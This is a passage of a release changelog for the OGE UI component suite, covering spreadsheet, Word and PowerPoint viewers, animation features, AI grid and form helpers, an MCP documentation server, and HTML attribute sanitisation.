  listener was registered before an OGE surface opened closed the OGE surface
  underneath in the same key press; modals, drawers, popups, popovers, menus and
  action sheets now claim the event.

### Tree view item context menu — `@oge-ui/navigation`, `@oge-ui/react-navigation`

- `itemContextMenu` / `onItemContextMenu` on the grid's `rowContextMenu` model:
  right-click, touch long-press, the Menu key or Shift+F10; push `items` and the
  tree opens its menu at the item and returns focus to it.
- `OgeContextMenuSource` gains `'touch'`: grid, tree list and tree view report a
  long-press as such.

### Floating windows in the top layer

- A window under a `transform`, `filter` or containment ancestor moves to the top
  layer like every other surface, and to the top of it when brought to the front.

### Part styling — `@oge-ui/overlay`, `@oge-ui/buttons` and their React layers

- **Classes and attributes on the parts you cannot reach from the host.** The
  modal takes `panelClass`, `backdropClass`, `bodyClass`, `bodyStyle` and
  `panelAttributes` (also as `OgeModalService.open()` / `useOgeModals().open()`
  options); the popover and `OgePopup` take `panelClass` and `panelAttributes`;
  the context menu takes `contextMenuPanelClass` / `contextMenuPanelAttributes`
  (React: `panelClass` / `panelAttributes`); the drop-down button takes
  `dropdownClass` / `dropdownAttributes`; the menubar takes `submenuClass` /
  `submenuAttributes`; `confirm()`, `alert()` and `prompt()` take `panelClass`,
  `backdropClass` and `panelAttributes`. Classes accept a string, an array or
  a `{ name: boolean }` map and join the component's own.
- **Component tokens.** `--oge-modal-bg / -border-color / -radius / -shadow /
-body-padding`, the same five for `--oge-popover-*`, `--oge-popup-border-color /
-radius / -shadow`, `--oge-menu-padding`, `--oge-menu-item-padding`,
  `--oge-button-radius` and `--oge-button-font-weight`. Unset, each follows the
  suite-wide token, so nothing changes until you set one; set on any element,
  they restyle only that component below it. The token reference lists them.

### Security

- **Attribute bags are filtered.** Every free-form attribute input —
  the new `*Attributes` inputs and the existing toolbar item / splitter pane
  `htmlAttributes` — drops event handlers (`on*`), `srcdoc`, `style`,
  `class`, script and markup URLs (`href`, `src`, `formaction`…) and the
  attributes the part sets itself, with one dev-mode warning per key.
  **Behaviour change:** a toolbar item or splitter pane `htmlAttributes` with a
  `class` or `style` key no longer writes it — use `cssClass` instead.
- Word and PowerPoint previews: a test now pins that only `http`, `https`,
  `mailto`, `tel`, `ftp` and `sms` hyperlink targets become links; the
  pages say so.

### Docs

- `llms-full.txt` carries the full design token table.
- Documented what the source already did: a modal `opened` written to `false`
  still fires `closed` (reason `'api'`); `busy` blocks user closes before
  `closing`; the panel's place in the DOM and the top layer, so popups need no
  `appendTo`; tree items carry `data-key`; filling a flex parent with the grid.
- `OgeInputSize` lists the 24 / 28 / 34 / 42px heights.

## 1.1.7 — 2026-11-09

Word and PowerPoint preview join the spreadsheet family, laid out to match what Office itself measures, and overlay popups stop being clipped by their ancestors.

### Word and PowerPoint preview — new entry points of the spreadsheet family (commercial, ADR 0006)

- **`@oge-ui/spreadsheet/powerpoint` and `@oge-ui/react-spreadsheet/powerpoint`**: a read-only
  `.pptx` viewer. Theme, master, layout and table-style inheritance, preset and free-form shapes,
  charts, SmartArt, pictures, tables, shadows, gradients and vertical text.
- **`@oge-ui/spreadsheet/word` and `@oge-ui/react-spreadsheet/word`**: a read-only `.docx` viewer
  that lays documents out into pages: the style chain, numbering, tables whose rows run over pages,
  pictures, charts, text boxes, headers and footers, footnotes and endnotes, columns and floating
  objects with text on both sides.
- Files are read in the browser with no dependency. Macros and embedded objects never run, external
  targets are never fetched, and whatever is not drawn is listed in the `issues` of the `loaded`
  event. Both entries are separate, so an application that only shows workbooks does not load them.
- Layout is measured against PowerPoint and Word. Line and page breaks depend on the fonts the
  browser has; where a font is missing, a metric-compatible face is used when one exists.

### Overlay, buttons and inputs

- **Surfaces under a `transform`, `filter` or containment ancestor are no longer misplaced or
  clipped.** Popups, menus, popovers, tooltips and modals move to the browser's top layer when such
  an ancestor exists, and stay where they are in the DOM.
- **`--oge-control-height-xs/sm/md/lg` tokens and an `xs` size** for buttons and input fields;
  override the tokens with `rem` values to scale the controls with the page.
- **Fixed:** input fields were taller than their nominal height (35 px at `md`, 32 px at `sm`), and
  a tag box with chips reached 41 px at `md`. All of them now match the button scale, so fields are
  a few pixels shorter than before.

### Search

- **Fixed:** Turkish dotless `ı` now folds with `I` and `i`, so `ılık` finds `ILIK`. Select search,
  type-ahead and autocomplete highlighting no longer depend on the host locale.

## 1.1.6 — 2026-10-24

The spreadsheet wave and Angular 21. A new commercial family — `@oge-ui/spreadsheet` and `@oge-ui/react-spreadsheet` over the dependency-free `@oge-ui/spreadsheet-engine` — shows `.xlsx` workbooks as Excel shows them, measured against Excel itself: fonts and row heights, number formats, borders and fills, charts, tables, sparklines and outline symbols, with columns and rows that resize and AutoFit as in Excel. Every Angular package now also runs on Angular 21.2, proven on every CI run by a new gate.

### Angular 21.2 support — every Angular package

- **The Angular packages run on Angular 21.2 as well as 22 and 23**: peer ranges are
  `>=21.2.0 <24.0.0` (were `>=22.0.0`). 21.2 is the floor because Signal Forms only gained
  `FormField` and the `Field` type then, and the forms package — which the grid builds on — uses
  both.
- **A new gate proves it on every CI run and before every release**
  (`npx nx run @oge/source:angular-compat-check`): each package is packed as npm installs it,
  installed without `--legacy-peer-deps` in a fresh app on Angular 21.2.0 and 21.2.25 with
  TypeScript 5.9, every component, directive and pipe compiled with strict templates and
  `skipLibCheck` off, and every family rendered in Chromium without a console error.
- `OgeDateBox` and `OgeCalendar` no longer declare `implements FormValueControl` — Angular 21
  types the contract's `min`/`max` as numbers. They still bind through `[formField]` by the
  contract's member names, now covered by a spec.

### Spreadsheet — new `@oge-ui/spreadsheet`, `@oge-ui/react-spreadsheet`, `@oge-ui/spreadsheet-engine` (commercial, ADR 0005)

- **An Excel viewer that looks like Excel.** `<oge-spreadsheet [source]="file">` /
  `<OgeSpreadsheet source={file}>` shows `.xlsx` and `.xlsm` workbooks read in
  the browser by a dependency-free reader. Column widths, row heights and
  header sizes come from Excel's own font metrics (26 fonts, every size); text
  fitting, `####`, spill over empty neighbours and General's digit budget were
  checked against 37,774 Excel samples, number formats against 258 recorded
  cases; borders, fills (all 17 patterns), gridlines and the selection were
  diffed against Excel's screen pixel by pixel.
- **What a workbook carries:** themes and tints, rich text, conditional formats
  (colour scales, data bars, all twenty icon sets, the value rules), frozen
  panes, merges, hidden rows and columns, right-to-left sheets, notes with
  Excel's marker, hyperlinks (sanitised; a cancelable `hyperlinkClick`),
  AutoFilter buttons, pictures (cropped, rotated, flipped), charts and dynamic-array
  spills with their blue frame and greyed follower formulas.
- **Works like Excel:** the keyboard map (Ctrl+arrows to the data edge, Shift
  to extend, Shift+F8 add mode, Ctrl+A region then all, Ctrl+Page Up/Down),
  find with wildcards, the name box (references and defined names), copy as
  text and Excel HTML, zoom with whole-pixel geometry, the status bar's
  Average / Count / Sum in the active cell's format, sheet tabs with colours,
  print of the used range.
- **The current Excel's chrome:** the formula bar, headers, selection tint,
  freeze line, sheet tabs and status bar are measured in today's Excel (for
  the web, 16.0.20611) — flat tabs with an underline, green-tinted selected
  headers, outlined fields — in light and dark. Excel's "All sheets" list sits
  beside the tabs, the name box lists the defined names, and the formula bar
  expands to the whole text (Ctrl+Shift+U); a header click makes the band's
  first cell active, as Excel does.
- **Charts, as Excel lays them out:** bar, column, line, area, pie, doughnut,
  scatter and bubble charts and their combinations (a secondary axis
  included) are drawn from the workbook's own chart parts — titles, legends,
  axes with Excel's automatic scale, gridlines, markers, smoothed lines, data
  labels, number formats and the file's manual layout. Measured on Excel's
  pictures of the corpus charts, the plot lands within 2 px of Excel's; pie
  percentages add up to 100% as Excel rounds them. Screen readers hear each
  chart's alt text or title. Radar, stock, surface, pie-of-pie and Excel 2016
  charts are kept and reported (`chart-type-not-shown`).
- **Excel tables, in their styles:** all 60 built-in table styles (embedded as
  Excel defines them) and the workbook's own — header and totals rows, banded
  rows and columns over the visible ones, first and last columns, the header's
  filter buttons and the resize handle — laid under each cell's own formatting
  as Excel lays them. Checked against Excel on 81 tables: every cell's fill and
  font and every pixel of the 3,157 lines between their cells.
- **Sparklines, pixel for pixel:** the line, column and win/loss sparklines a
  sheet carries are drawn in their cells — merged ones across the merge —
  over the fill and under the text, from data on any sheet: markers and the
  high, low, first, last and negative points in the group's colours, the
  axis, empty cells as gaps, zeros or joined, hidden data left out or shown,
  individual, group and custom axis ends, date axes, right-to-left groups and
  sheets. Read off Excel's screen on 1,699 corpus sparklines at 75–150% zoom,
  1,694 match pixel for pixel and the other five land a pixel apart on
  half-pixel ties. Screen readers hear a sparkline cell's kind and data. A
  "Sparklines" sample joins the docs.
- **Columns and rows resize as in Excel:** drag a header's edge — Excel's
  `Width: 8.43 (64 pixels)` tooltip and a guide line follow the pointer, every
  selected column or row takes the size, dragging past the start hides it,
  Escape drops the drag — and double-click it to AutoFit, sized by the rules
  read off Excel's own AutoFit — 225 of the 226 corpus cases the engine can
  measure match it to the pixel: the measured text, General numbers' digit
  slots, a long text's extra margin, indents, rotated, vertical
  and stacked text, wrapped lines, merged cells left out and hidden rows
  counted. A protected sheet keeps its sizes unless it allows formatting them.
  The core exposes it all (`resizeColumns`, `resizeRows`, `autofitColumns`,
  `autofitRows`), and every change is announced.
- **Sizes from the keyboard too:** Shift+F10 (or the menu key) on whole
  columns or rows — or a right-click on a header — opens the header's menu:
  Column width… / Row height…, AutoFit, Hide, Unhide. Its dialog takes
  characters or points and converts them as Excel does (12.5 characters are
  93 px, 0.5 are 6), keeping a width to Excel's 1/256 of a digit.
- **Row heights rounded as Excel rounds them:** a height off the pixel grid
  now shows rounded down, as Excel shows it — 15.6 pt is 20 px, 13.8 pt 18 px
  (27 heights measured).
- **Rows open as Excel opens them:** Excel fits every row it has no custom
  height for when it opens a file, whatever height the file stores, and so
  does the viewer now — so a workbook another tool wrote shows Excel's rows,
  not the tool's. A row style, a column style and an empty styled cell count;
  so do an accounting underline and raised or lowered text, which make a row
  taller; a merge within a row counts its font only; a sheet's custom default
  holds only for the rows the file does not list, and a hidden-by-default
  (`zeroHeight`) sheet shows every row it lists. 205 rows read off Excel, on
  open and after AutoFit, are the new corpus; AutoFit gives the same heights.
  A height Excel saved stays where the fit would hang on measuring text
  (wrapped or rotated text) until the column is resized.
- **Rich text in its own fonts:** a run that names its face in a cell whose
  font is the theme's (Calibri, Aptos) now shows in that face, as in Excel,
  instead of the theme font.
- **Tints exactly as Excel paints them:** theme colours lighter or darker by a
  tint now match Excel to the bit (190 of 190 measured), not within 2/255.
- **Outline symbols:** grouped rows and columns show Excel's brackets, plus
  and minus buttons and level buttons beside the headers; hidden rows and
  columns get Excel's double line. Groups collapse and expand from the
  buttons and from the keyboard (Alt+Shift+Up / Down), announced for screen
  readers; `showOutlineSymbols` turns the symbols off.
- **Accessible:** a `role="grid"` whose active cell is its
  `aria-activedescendant`; selections, sheet switches, copies, zoom and find
  results are announced. Every string is in `OgeSpreadsheetMessages`
  (templates with ICU plurals), translated in all eleven locale packs.
- **Safe with untrusted files:** macros are kept and never run (the viewer says
  so); external links are never fetched; what the reader cannot show as Excel
  does is listed in `loaded`'s `issues`. A strict CSP needs
  `img-src 'self' data: blob:`.
- **One engine, two render layers.** The engine is DOM-free (it runs in Web
  Workers and Node) and holds the whole viewer — the React component only
  binds, StrictMode- and SSR-safe. Part of OGE UI Pro, which now covers seven
  families at the same price.

### Fixes — `@oge-ui/overlay`

- **Action sheet keys move the tab stop at once**: an arrow, Home or End key
  in the action sheet moves the roving tab stop as it moves the focus, so a
  Tab pressed before the next render no longer lands on the item the key left.

## 1.1.5 — 2026-10-19

The AI wave and the motion layer. AI: the grid assistant, smart paste, AI columns, a chat surface and a free MCP server (`@oge-ui/mcp`) for coding assistants. Motion: a shared layout-motion layer drives animated grid rows, expand/collapse, sliding tab ink, overlay exit fades, a drop settle for every pointer drag, calendar and list transitions, and chart data tweens. All of it honours reduced motion. Also in this release: OGE UI Pro license keys, a Russian locale pack, and pricing and comparison pages on the docs site.

### MCP server — new `@oge-ui/mcp` (MIT)

- **The suite's docs inside your coding assistant.** `claude mcp add oge-ui -- npx -y @oge-ui/mcp`
  (or one `mcpServers` entry in Cursor, VS Code, Windsurf, Zed) and the
  assistant can call `list_packages`, `get_package_docs`, `search_docs` and
  `get_setup`. Every package's generated `llms.txt` is bundled, so answers
  are offline and match the installed version. Dependency-free Node over
  stdio; `createOgeMcpServer()` is exported for embedding.

### Chat — `@oge-ui/ai`, `@oge-ui/react-ai`, `@oge-ui/behavior`, `@oge-ui/locales`

- **A conversation surface.** `<oge-chat [(conversation)]>` / `<OgeChat conversation onConversationChange>`:
  a polite `role="log"` message list, a composer that grows with its text
  (Enter sends, Shift+Enter adds a line, Escape stops a reply), suggestion
  chips, a typing indicator, stop and retry. With a transport, replies come
  from the model with the recent history (`historyLimit`) and your
  `instructions`; with `transport: null` it is a plain chat whose replies the
  host adds through `addMessage()`.
- **Text, never HTML.** Messages render as text with preserved line breaks;
  the cancelable `sending` event can veto a message.
- `OgeChatCore` in `@oge-ui/behavior` is the shared machine — usable on its
  own for a custom chat UI. Strings in all eleven locale packs.

### AI column — `@oge-ui/ai`, `@oge-ui/react-ai`, `@oge-ui/behavior`, `@oge-ui/locales`

- **A column the model fills.** `createOgeAiColumn({ prompt, inputs, keyField, values? })`
  plus `<oge-ai-cell [column] [row]>` / `<OgeAiCell column row>` in a cell
  template: a sentiment, a category, a score or a summary per row. The
  visible rows go out in batched requests (`batchSize`, `maxConcurrent`),
  values are validated (`coerceOgeAiValue`; a choice column accepts only its
  listed values), cached per row and shown with a shimmer while pending and a
  retry when a row failed. `values()` / `fill(rows)` hand the results back to
  write into your data for sorting, filtering or export.
- **Explicit about data.** Unlike the assistant and smart paste, an AI column
  sends row data — exactly the `inputs` fields of the rows being shown.
- `formatOgeAiValue` is the display rule smart paste and AI cells share.

### Smart paste — `@oge-ui/ai`, `@oge-ui/react-ai`, `@oge-ui/forms`, `@oge-ui/react-forms`, `@oge-ui/behavior`, `@oge-ui/locales`

- **Fill a form from copied text.** `<oge-smart-paste [target]="form">` /
  `<OgeSmartPaste target={formRef}>` reads the clipboard (an email, a
  signature, a table row), asks the model for field values and shows a
  Now → New table before writing them (`mode: 'preview'`, default) or writes
  them at once (`'apply'`). Undo restores the replaced values. When the
  clipboard cannot be read, a text box takes the paste.
- **Validated like the grid assistant.** Values must name a writable field,
  coerce to its type (dates as local days) and, for choice fields, be one of
  the listed values; read-only fields are never offered. The request carries
  the field catalog and the pasted text — **never the form's current
  values** — and labels the text as data, not instructions.
- New form method `describeFields()` in both layers (`ogeDescribeFormFields`
  in behavior); `coerceOgeAiValue` is now the one coercion rule both AI
  features share. Strings in all eleven locale packs.

### Expand/collapse motion — `@oge-ui/behavior`, `@oge-ui/navigation`, `@oge-ui/react-navigation`, `@oge-ui/tree-list`, `@oge-ui/react-tree-list`, `@oge-ui/grid`, `@oge-ui/react-grid`, `@oge-ui/layout`

- **Tree view.** Expanding a node glides the rows below it down and slides
  the revealed children in with a small stagger (`--oge-motion-stagger` per
  row, at most six steps); collapsing glides the rows below up while the
  hidden children fade out as ghosts. A drop, a reparent and a search filter
  glide too; scrolling a virtualized tree never animates. Both render
  layers, through `OgeRowMotionCore`.
- **Row motion, all grid families.** Rows joining the window now slide in
  (fade + 4px) staggered instead of scaling in, and rows leaving it (a
  collapse, a filter) fade out as an inert ghost cloned into the rows' own
  container — under the sticky header, inside the themed subtree, with no
  id, role, row index, key or test id — while the real row is removed at once.
  On-screen rows are now clipped to the window as well as the scroll box,
  so a grid without a height still animates. New `OgeRowMotionOptions.order`
  (`'dom'` maps the n-th element to the n-th node) and
  `OgeLayoutAnimatorOptions.enterKeyframes` / `enterStagger`.
- **Grid detail rows** open from `0fr` to their content height with a fade
  (`grid-template-rows`, no measuring); closing removes the row while its
  ghost fades and the rows below glide up. The detail padding moved to a new
  `.oge-detail-content` wrapper inside `.oge-detail-cell`. Virtualized grids
  skip the height reveal (their rows are measured right after rendering).
  Group expand/collapse glides through the row motion.
- **`tokens.collapse(...)` SCSS mixin** — the accordion's height technique,
  shared: `closed` / `open` / `transition` / `enter` (`@starting-style` for a
  node rendered only while open), with `$duration`, `$easing`, `$fade` and
  `$clip` (`block` lets content overflow sideways). The accordion and the
  grid detail row use it; reduced motion drops the transition.

### Grid motion — `@oge-ui/behavior`, `@oge-ui/grid`, `@oge-ui/react-grid`, `@oge-ui/tree-list`, `@oge-ui/react-tree-list`, token hygiene across packages

- **Animated rows** (`animateRows`, default `true`, same name in Angular and
  React; grid and tree list). When a sort, a filter, grouping, an
  expand/collapse, a row drop or a keyboard row move re-orders the rendered
  rows, the rows on screen glide to their new slots (FLIP keyed by row key,
  at most 60 on-screen rows) and rows joining the view fade in. Scrolling,
  a virtual jump, a page change, an entirely new row set and remote
  (windowed) scrolling never animate, and reduced motion applies every
  change at once. The decision logic is `ogeRowMotionDecision` /
  `OgeRowMotionCore` in `@oge-ui/behavior`, shared by both render layers.
- **Pinned-column edge shadow.** While content scrolls under a pinned
  group, the column bordering it casts a separator shadow (new
  `--oge-shadow-pinned-color` token with dark and high-contrast values;
  mirrored in RTL; a solid `CanvasText` rule under forced colors). The
  viewport carries `oge-pin-shadow-start` / `-end` from the scroll position
  (`ogeSyncPinnedShadows`), the bordering cells `oge-pin-edge-start` /
  `-end` (`OgeGridColumnLayoutCore.pinnedEdgeOf`).
- **Token fallbacks removed.** 24 `var(--oge-<shared token>, …)` fallbacks
  in grid, pivot, tree list, calendar, switch, gantt, BPMN and the overlay
  layers are gone — the shared tokens are always declared, so the
  fallbacks only misled; `themes.spec.ts` now fails on a new one. The FAB
  speed-dial stagger reads `--oge-motion-stagger` instead of a raw `30ms`.

### Inputs, forms and upload motion — `@oge-ui/behavior`, `@oge-ui/inputs`, `@oge-ui/react-inputs`, `@oge-ui/buttons`, `@oge-ui/react-buttons`, `@oge-ui/forms`, `@oge-ui/react-forms`, `@oge-ui/upload`, `@oge-ui/react-upload`

- **The calendar moves the way you travel.** Paging months, years or decades
  slides the new view in from the side you went to (mirrored in RTL), and
  zooming between the month, year and decade views scales it in — in the
  standalone calendar and in every date-box / date-range popup. The view is
  keyed by the visible month, so moving the keyboard focus inside a month
  never replays it, and the roving focus still lands on the new month after
  PageUp/PageDown. A polite live region now announces the visible month,
  year or decade (the label button's accessible name stays the zoom action).
- **Selection pills slide.** A single-select toggle group and a
  single-select button group move a translucent selection pill from the old
  segment to the new one (`--oge-motion-duration-layout` +
  `--oge-motion-easing-spring`); multiple mode and solid-severity segments
  keep the plain swap.
- **Validation errors no longer push the form down in one jump.** An error
  appearing in an empty dynamic subscript opens its row
  (`grid-template-rows: 0fr → 1fr`) while it fades in; replacing a hint just
  fades.
- **Reorders and transfers glide.** List-box reorders (Alt+↑/↓, drag,
  `reorderItem()`) and transfer-list moves FLIP the options to their new
  slots — a moved item travels from one list to the other.
- **Upload rows enter and leave.** Added files slide in, a removed row
  (button, Delete/Backspace, `removeFile()`) fades out through an exit ghost
  while the rows below close up, and an uploaded file's glyph gets a check
  badge that pops in and draws its tick.
- **Conditional form fields fade in.** A `visibleWhen` field that appears
  fades in and the fields below glide to make room, per grid (a group moves
  as one).
- Reduced motion, the first render and the visual baselines keep the plain
  final layout. No new inputs or props. **Behavior API (additive):**
  `calendarViewKey`, `calendarViewMotion`, `OgeCalendarView`,
  `OgeCalendarViewMotion`, `createOgeIndicatorGlide({ shape: 'box' })` +
  `OgeIndicatorShape`, `glideButtonGroupPill`,
  `OGE_BUTTON_GROUP_PILL_CLASS`, `ogeTransferOptionEntries`,
  `createOgeFormItemMotion`, `OgeFormItemMotion`, `OGE_FORM_ITEM_ATTR`.

### Layout, navigation and overlay motion — `@oge-ui/behavior`, `@oge-ui/layout`, `@oge-ui/react-layout`, `@oge-ui/navigation`, `@oge-ui/react-navigation`, `@oge-ui/overlay`, `@oge-ui/react-overlay`

- **Chip list:** removing a chip glides the rest into the gap while the
  removed one fades out (an exit ghost — the real node still goes at once,
  so focus moves on exactly as before).
- **Timeline:** entries appended after the first render fade in (keyed by
  `key`, else their index); the first render and re-renders of known
  entries never animate.
- **Stepper:** the connector out of a completed step fills towards the next
  one (a `scaleX` pseudo-element over the track, `scaleY` in the vertical
  layout, mirrored under RTL) and the step content fades in on every step
  change. The connector is now two pseudo-elements in a grid item; its
  geometry is unchanged.
- **Splitter:** collapsing or expanding a pane animates the grid tracks
  (`--oge-motion-duration-base` + `-easing-standard`) between the resolved
  sizes; drags and keyboard resizes never animate and stop a running one.
- **List view / data view:** a filter, a sort, a load-more or a page change
  glides the kept items to their new places, fades new ones in and leaving
  ones out — the non-virtualized list only; virtual rows never animate.
- **Overlays:** closing a floating window (`OgeWindow`) fades it out, and
  closing the action sheet fades its backdrop while the sheet slides back
  down — both through exit ghosts, with the real surface removed
  synchronously.
- **Toast stack mode — new `toastStacked` config (both layers, default
  `false`).** Each toast region collapses into a deck — the newest toast in
  front, two more peeking behind it — that expands into a list while the
  pointer or focus is in it (pausing every timer in the region), and toasts
  swipe away sideways (new close reason `'swipe'`). Every move glides on
  transforms; reduced motion switches at once.
- **Behavior API (additive):** `createOgeTrackAnimator`,
  `ogeActionSheetExitGhost`, `ogeWindowExitGhost`, `ogeLayoutToastStack`,
  `beginOgeToastSwipe`, `ogeToastSwipeDismisses`, `OGE_TOAST_STACK_VISIBLE`,
  `OGE_TOAST_SWIPE_DISMISS`, `OgeToastCore.setRegionExpanded()` /
  `isExpanded()`, `OgeToastRegion.stacked` / `.expanded`,
  `OgeToastDefaults.stacked`; `createOgeLayoutAnimator` takes
  `exitParent`, `enterKeyframes` and `exitKeyframes`; `ogeExitGhost` takes
  `parts` (descendants of the ghost with their own keyframes).

### Tab and overlay motion — `@oge-ui/behavior`, `@oge-ui/tabs`, `@oge-ui/react-tabs`, `@oge-ui/overlay`, `@oge-ui/react-overlay`

- **The tab ink slides.** Selecting another tab moves the underline from the
  old tab to the new one (`--oge-motion-duration-layout` +
  `--oge-motion-easing-spring`) instead of swapping it in place — for the
  default and the content-fitted (`indicatorFit: 'content'`) ink, horizontal
  and vertical strips, start and end placements and RTL. The first render,
  reduced motion and forced colors keep the plain CSS ink (which is also
  what the visual baselines capture); pill (`secondary`) strips are
  unchanged. No new inputs or props.
- **Drag-reordered tabs glide** to their new slots (`createOgeLayoutAnimator`)
  instead of jumping.
- **Overlays fade out on close.** Popups, dropdown editors, menus and
  submenus, context menus, popovers, tooltips and modal dialogs (including
  the alert / confirm / prompt dialogs) leave with a short opacity fade
  (`--oge-motion-duration-fast` + `--oge-motion-easing-accelerate`) instead
  of vanishing. The fade runs on an `aria-hidden`, inert clone: the real
  surface is still removed synchronously, so focus return, `inert` release,
  `closed` events and tests see the same immediate close. Toasts and the
  drawer keep their own exits.
- **Behavior API (additive):** `createOgeIndicatorGlide`, `ogeIndicatorEdge`,
  `ogeIndicatorRect`, `OGE_INDICATOR_GLIDE_ATTR`, `ogeModalExitGhost`,
  `OGE_EXIT_FADE`; `ogeExitGhost` takes a `parent` (the ghost keeps the
  theme and stacking context it lived in), keeps the element's own
  `z-index` and starts from the settled look (the clone's CSS enter
  animations are finished at once).

### Chart tweens — `@oge-ui/charts-engine`, `@oge-ui/charts`, `@oge-ui/react-charts`

- **Chart updates no longer jump.** After the first-render draw-in, every
  data change animates: bars, points and candles are matched by series name
  and category and glide to their new geometry. New marks grow from the
  value baseline, removed ones shrink into it, and line and area paths morph
  point by point, resampling when the point count changes. New data arriving
  mid-tween continues from the frame on screen. Column/bar, line, spline,
  area and scatter are covered, plus the overlays drawn with them (guides,
  annotations, indicator paths). Resizes, zoom and pan stay immediate.
- **Legend toggles fade.** A hidden series fades out while the value axis
  re-scales: kept ticks and grid lines slide to their new place, new ones fade
  in from where their value sat. Showing it again reverses that.
- **Pie and doughnut arc tween.** Slices sweep to their new angles; a new
  slice opens from the seam where it appears and a removed one closes onto its
  neighbours. `OgePieChart` gains the `animation` input / prop
  (`boolean | OgeChartAnimationOptions`, default `true`), with the same options
  as the cartesian chart.
- **The easing presets follow the motion tokens.** `easeOut` reads
  `--oge-motion-easing-decelerate`, `easeIn` reads `-accelerate`, and
  `ease`/`easeInOut` read `-standard`. The old curves remain only as SSR
  fallbacks, so retiming the suite from `:root` retimes the charts too. The
  draw-in, gauges and tweens share the curve.
- `animation: false` and `prefers-reduced-motion: reduce` turn the tweens off
  along with everything else. The gauges keep their own CSS transitions.
- Engine: `cartesianTweenFrame`, `interpolateChartFrames`,
  `cartesianShouldTween`, `pieTweenFrame`, `interpolatePieFrames`,
  `pieShouldTween`, `interpolateChartPath`, `createChartTweenDriver`,
  `chartEasingFunction`, `chartAnimationEasing` and `chartValueBaselinePx`.
  The view models gain optional fields: `OgeChartRenderSeries.fade`, `value` /
  `opacity` on axis labels, and `axis` / `value` / `pane` / `opacity` on grid
  lines. A "Live data" demo is on the charts overview.

### Layout motion — `@oge-ui/behavior`, `@oge-ui/layout`, `@oge-ui/react-layout`, `@oge-ui/grid` (tokens), `@oge-ui/locales`

- **Nothing teleports in the tile layout any more.** Dragging a tile lifts it
  off the page and the neighbours reflow live around the slot it would land
  in; on release it settles into place with a spring, and Escape glides it
  back. Keyboard moves, `applyState()` and `moveTile()` / `resizeTile()`
  glide the same way; added tiles fade in and removed ones fade out.
- **Keyboard pick-up.** Space (or Enter) picks the focused tile up, the
  arrows move it with the same live preview, Space drops it and Escape — or
  moving focus away — puts it back; every step is announced (new
  `pickedUp` / `dropped` messages, translated in all 11 locale packs).
  `Ctrl+Arrow` still moves at once. On Apple platforms the hint and
  `aria-keyshortcuts` say ⌘ (the hint's new `{modifier}` placeholder).
- **Resizing follows the pointer**: an outline tracks it pixel for pixel with
  a "2 × 1" badge while the tile snaps to whole tracks underneath and the
  neighbours glide out of the way. Drags and resizes auto-scroll the page or
  the nearest scroll container.
- **Resting polish:** tiles rise to `--oge-shadow-card-hover` under the
  pointer, the grip fades in on hover / focus, the resize handle is drawn as
  two diagonal strokes.
- **One motion layer for the whole suite** in `@oge-ui/behavior`:
  `createOgeLayoutAnimator` (FLIP with in-flight interruption, enter and
  exit), `ogeExitGhost`, `ogeSettleGhost`, `ogeMotionTiming`,
  `ogeSpringEasing`, `ogeMotionEnabled` and `ogeScrollParent`. All of it
  no-ops under reduced motion and without the Web Animations API (SSR,
  jsdom). `createDragGhost` now lifts its preview and `destroy(to)` settles
  it; `beginPointerDragDrop` takes `settleTo` and glides a cancelled ghost
  back. `createAutoScroller` handles the page scroller.
- **New tokens:** `--oge-motion-duration-layout`,
  `--oge-motion-easing-spring` (a CSS `linear()` spring),
  `--oge-motion-stagger`, `--oge-shadow-card-hover`, `--oge-shadow-drag`,
  `--oge-drag-scale` and `--oge-drop-placeholder-border` / `-bg`, with
  dark and high-contrast values.

### Drop settle everywhere — `@oge-ui/behavior`, grids, tree lists, inputs, pivot, scheduler, kanban, gantt (Angular + React)

- **Every pointer drag now lands.** On release the floating preview glides
  into the dropped item's new place instead of vanishing, and a cancelled
  or missed drop glides it back: grid row and header drags, group chips and
  the column chooser (`@oge-ui/grid` / `@oge-ui/react-grid`), tree-list row
  reparenting, header and chooser drags (`@oge-ui/tree-list` /
  `@oge-ui/react-tree-list`), tree-view node moves (a vetoed move returns
  home; a node dropped inside a collapsed parent lands on that parent), list
  box reorder and transfer-list moves (`@oge-ui/inputs` /
  `@oge-ui/react-inputs`), pivot field chips (`@oge-ui/pivot-engine`) and
  external scheduler drops (an accepted drop lands on the slot preview, a
  refused one returns home). A row dropped on another grid of a
  `rowDragGroup` still just disappears — that grid's consumer decides where
  it goes.
- **Kanban** (`@oge-ui/kanban`, `@oge-ui/react-kanban`): the lifted card
  settles into its new slot — straightening and setting down on the way —
  or back to its origin on Escape, a missed drop or a vetoed `cardMoving`;
  a transfer lands it on the other board. Cards glide when a keyboard move,
  the menu, a peer transfer, a search, a filter chip or a sort reshapes
  the board, and reappearing cards fade in.
- **Gantt** (`@oge-ui/gantt`, `@oge-ui/react-gantt`): after a bar drag or a
  `Ctrl+Arrow` move, the bar and every successor the commit rescheduled
  glide to their new dates.
- New `@oge-ui/behavior` helpers for the lookups: `ogeOwnedElement`,
  `ogeGridRowElement`, `ogeGridHeaderSettleElement`,
  `ogeTransferOptionElement`. All motion no-ops under reduced motion and
  without the Web Animations API.

### AI grid assistant — new `@oge-ui/ai` and `@oge-ui/react-ai` (MIT), `@oge-ui/behavior`, `@oge-ui/grid`, `@oge-ui/react-grid`, `@oge-ui/locales`

- **Ask the grid in plain language.** `<oge-grid-assistant [target]="grid">` /
  `<OgeGridAssistant target={gridRef}>` turns a sentence — "orders over 500
  from İzmir this month, newest first" — into a sort, filter, grouping,
  search or column-visibility change. `mode: 'preview'` (default) shows the
  proposal with Apply / Discard, `mode: 'apply'` applies at once; Undo steps
  back; follow-ups build on the current state; the model may ask back.
  Cancelable `applying`, plus `applied`, `undone` and `errorOccurred`.
- **Any model, no surcharge, no hosted service.** Transports for your own
  backend (`createOgeAiHttpTransport`), every OpenAI-compatible server —
  OpenAI, Azure OpenAI, Ollama, vLLM, LM Studio (`createOgeOpenAiTransport`) —
  and Anthropic (`createOgeAnthropicTransport`); any object with
  `complete(request, { signal })` works. Sending a key from a browser needs
  `dangerouslyAllowBrowser`.
- **Private and validated.** The model sees column names, types and lookup
  values, never rows; `columns` and `capabilities` narrow it further. Every
  reply is checked against the columns and passes
  `sanitizeGridStateSnapshot` before it reaches the grid; dropped parts are
  reported.
- The engine (`OgeGridAssistantCore`, the request builder, the reply
  validator, the transports and the message catalog) lives in
  `@oge-ui/behavior`, so both layers run one copy. New grid method
  `describeColumns()` in both layers. Every `@oge-ui/locales` pack carries an
  `ai` slice (merge it into `provideOgeAiConfig` / `<OgeAiConfigProvider>`;
  `provideOgeLocale()` leaves the AI config alone because it carries the
